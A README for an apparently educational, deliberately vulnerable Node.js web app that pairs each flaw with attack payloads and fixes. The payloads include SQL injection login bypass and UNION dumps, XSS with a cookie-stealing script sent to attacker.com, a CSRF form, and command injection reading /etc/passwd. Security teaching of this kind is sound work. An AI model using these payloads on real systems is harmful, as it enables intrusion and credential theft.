# 🔓 VulnLab — Intentionally Vulnerable Web Application

> **FOR EDUCATIONAL USE ONLY — Run in a local lab environment. Never deploy publicly.**

VulnLab is a deliberately insecure Node.js web application designed for learning
web application penetration testing and ethical hacking.

---

## 📁 Project Structure

```
vulnlab/
├── app.js                    ← Express server entry point
├── package.json
├── db/
│   └── database.js           ← SQLite schema + seed data
├── routes/
│   ├── auth.js               ← Login/Register (SQLi, Broken Auth)
│   ├── dashboard.js          ← Dashboard, Profile (IDOR, CSRF)
│   ├── comments.js           ← Comments (Stored XSS, Reflected XSS)
│   ├── upload.js             ← File Upload (Unrestricted Upload, CMDi)
│   ├── admin.js              ← Admin Panel (Broken Access Control)
│   └── search.js             ← Search (SQL Injection, XSS)
├── views/
│   ├── partials/
│   │   ├── header.ejs
│   │   └── footer.ejs
│   ├── login.ejs
│   ├── register.ejs
│   ├── dashboard.ejs
│   ├── profile.ejs
│   ├── search.ejs
│   ├── comment_search.ejs
│   ├── upload.ejs
│   ├── fileinfo.ejs
│   ├── admin.ejs
│   ├── message.ejs
│   └── error.ejs
└── public/
    ├── css/style.css
    └── uploads/              ← Uploaded files (publicly accessible)
```

---

## ⚙️ Setup Instructions

### Prerequisites
- Node.js v16 or higher (`node --version`)
- npm (`npm --version`)

### Step 1: Install Dependencies
```bash
cd vulnlab
npm install
```

### Step 2: Start the Server
```bash
node app.js
```

### Step 3: Open in Browser
```
http://localhost:3000
```

The SQLite database is **auto-created** on first run with seed users.

### Optional: Auto-restart on file changes
```bash
npm run dev
```

---

## 👤 Default Credentials

| Username | Password  | Role  |
|----------|-----------|-------|
| admin    | admin123  | admin |
| alice    | password  | user  |
| bob      | bob12345  | user  |
| charlie  | charlie   | user  |

> ⚠️ All passwords stored in **plain text** in the database — by design!

---

## 🎯 Vulnerability Map & Attack Guide

---

### 1. SQL Injection (SQLi)

**Location:** Login form (`/login`) and Search (`/search`)

**Type A — Authentication Bypass (Login)**
```
Username: admin' --
Password: anything

Username: ' OR '1'='1' --
Password: anything
```
**Why it works:** The query becomes:
```sql
SELECT * FROM users WHERE username='admin' --' AND password='...'
-- Everything after -- is commented out
```

**Type B — UNION-Based Data Extraction (Search)**
```
' UNION SELECT id,username,password,email,role,bio FROM users --
' UNION SELECT 1,password,3,4,5,6 FROM users WHERE username='admin' --
```

**Fix:**
```javascript
// Use parameterized queries
db.prepare("SELECT * FROM users WHERE username=? AND password=?")
  .get(username, password);
```

---

### 2. Cross-Site Scripting (XSS)

**Location:** Comments (`/dashboard`, `/comments/search`), Profile bio

**Type A — Stored XSS** (Comment box)
```html
<script>alert('Stored XSS')</script>
<img src=x onerror="alert(document.cookie)">
<svg onload="alert(1)">
<script>document.location='http://attacker.com/?c='+document.cookie</script>
```

**Type B — Reflected XSS** (Search URL)
```
/comments/search?q=<script>alert('Reflected XSS')</script>
/search?q=<img src=x onerror=alert(1)>
```

**Why it works:** EJS uses `<%- %>` which renders raw HTML without escaping.

**Fix:**
```ejs
<!-- Use <%= %> instead of <%- %> for user content -->
<%= comment.content %>

<!-- Or sanitize input before storing -->
const clean = sanitizeHtml(content, { allowedTags: [] });
```

---

### 3. Cross-Site Request Forgery (CSRF)

**Location:** Profile update, Comment post, Admin actions

**Attack — Create this HTML on attacker's site:**
```html
<html>
<body onload="document.forms[0].submit()">
  <form action="http://localhost:3000/dashboard/profile/2/update"
        method="POST">
    <input name="bio" value="Hacked by CSRF!">
    <input name="email" value="attacker@evil.com">
  </form>
</body>
</html>
```
When the logged-in victim visits this page, their profile is silently updated.

**Fix:**
```javascript
// Install csurf middleware
const csrf = require('csurf');
app.use(csrf());

// In form: <input type="hidden" name="_csrf" value="<%= csrfToken() %>">
// In route: token is auto-validated
```

---

### 4. Insecure Direct Object Reference (IDOR)

**Location:** User profiles (`/dashboard/profile/:id`), Messages (`/dashboard/message/:id`)

**Attack:**
```
/dashboard/profile/1   → View admin's profile + plain-text password
/dashboard/profile/2   → View alice's profile
/dashboard/message/1   → Read anyone's private message
```

**Fix:**
```javascript
// Always check ownership
if (req.session.user.id !== parseInt(req.params.id)) {
  return res.status(403).send('Forbidden');
}
```

---

### 5. Unrestricted File Upload

**Location:** `/upload`

**Attacks:**
```
1. Upload xss.html containing: <script>alert('XSS')</script>
   Then visit: http://localhost:3000/uploads/xss.html

2. Upload a file with path traversal name: ../../../evil.js

3. Upload malware disguised as: photo.jpg.exe
```

**Fix:**
```javascript
const fileFilter = (req, file, cb) => {
  const allowed = ['image/jpeg', 'image/png', 'image/gif'];
  if (allowed.includes(file.mimetype)) {
    cb(null, true);
  } else {
    cb(new Error('Only images allowed'), false);
  }
};
// Also: rename files to UUIDs, store outside web root
```

---

### 6. Command Injection

**Location:** `/upload/info?file=PAYLOAD`

**Attack:**
```
/upload/info?file=x;id
/upload/info?file=x;whoami
/upload/info?file=x;ls -la
/upload/info?file=x;cat /etc/passwd
/upload/info?file=x|uname -a
```

**Why it works:** Input goes directly into `exec('file public/uploads/' + filename)`.

**Fix:**
```javascript
const { execFile } = require('child_process');
const safeName = path.basename(filename); // Strip path traversal
const safePath = path.join(__dirname, '../public/uploads', safeName);
execFile('file', ['-b', safePath], callback);
```

---

### 7. Sensitive Data Exposure

**Location:** Database, Admin Panel, Profile pages

**Issues:**
- Passwords stored as plain text
- Passwords visible in profile IDOR
- Full DB dump via SQLi UNION attack
- Raw SQL errors shown to users

**Fix:**
```javascript
const bcrypt = require('bcrypt');
// On register:
const hash = await bcrypt.hash(password, 12);
db.prepare("INSERT INTO users (password) VALUES (?)").run(hash);

// On login:
const match = await bcrypt.compare(inputPassword, user.password);
```

---

### 8. Broken Authentication

**Issues:**
- Weak session secret (`abc123`)
- Session not regenerated after login (session fixation)
- `httpOnly: false` (JS can read session cookie)
- No rate limiting on login (brute force possible)
- Logout doesn't destroy session

**Fix:**
```javascript
app.use(session({
  secret: require('crypto').randomBytes(64).toString('hex'),
  cookie: { httpOnly: true, secure: true, sameSite: 'strict' }
}));

// On login success:
req.session.regenerate((err) => {
  req.session.user = { id: user.id, username: user.username };
  res.redirect('/dashboard');
});

// On logout:
req.session.destroy(() => res.redirect('/login'));
```

---

## 🛡️ Tools to Practice With

| Tool | Use Case |
|------|----------|
| **Burp Suite** | Intercept & modify requests, SQLi, XSS |
| **sqlmap** | Automated SQL injection: `sqlmap -u "http://localhost:3000/search?q=test" --dbs` |
| **OWASP ZAP** | Automated scanning |
| **curl** | Manual request testing |
| **Browser DevTools** | Cookie inspection, XSS testing |

---

## ⚠️ Disclaimer

This application contains **real, working vulnerabilities** by design.
- Only run in an isolated local environment
- Never expose to a network or the internet
- Do not use techniques learned here on systems you don't own
- For legal practice targets, use: HackTheBox, TryHackMe, PortSwigger Web Academy
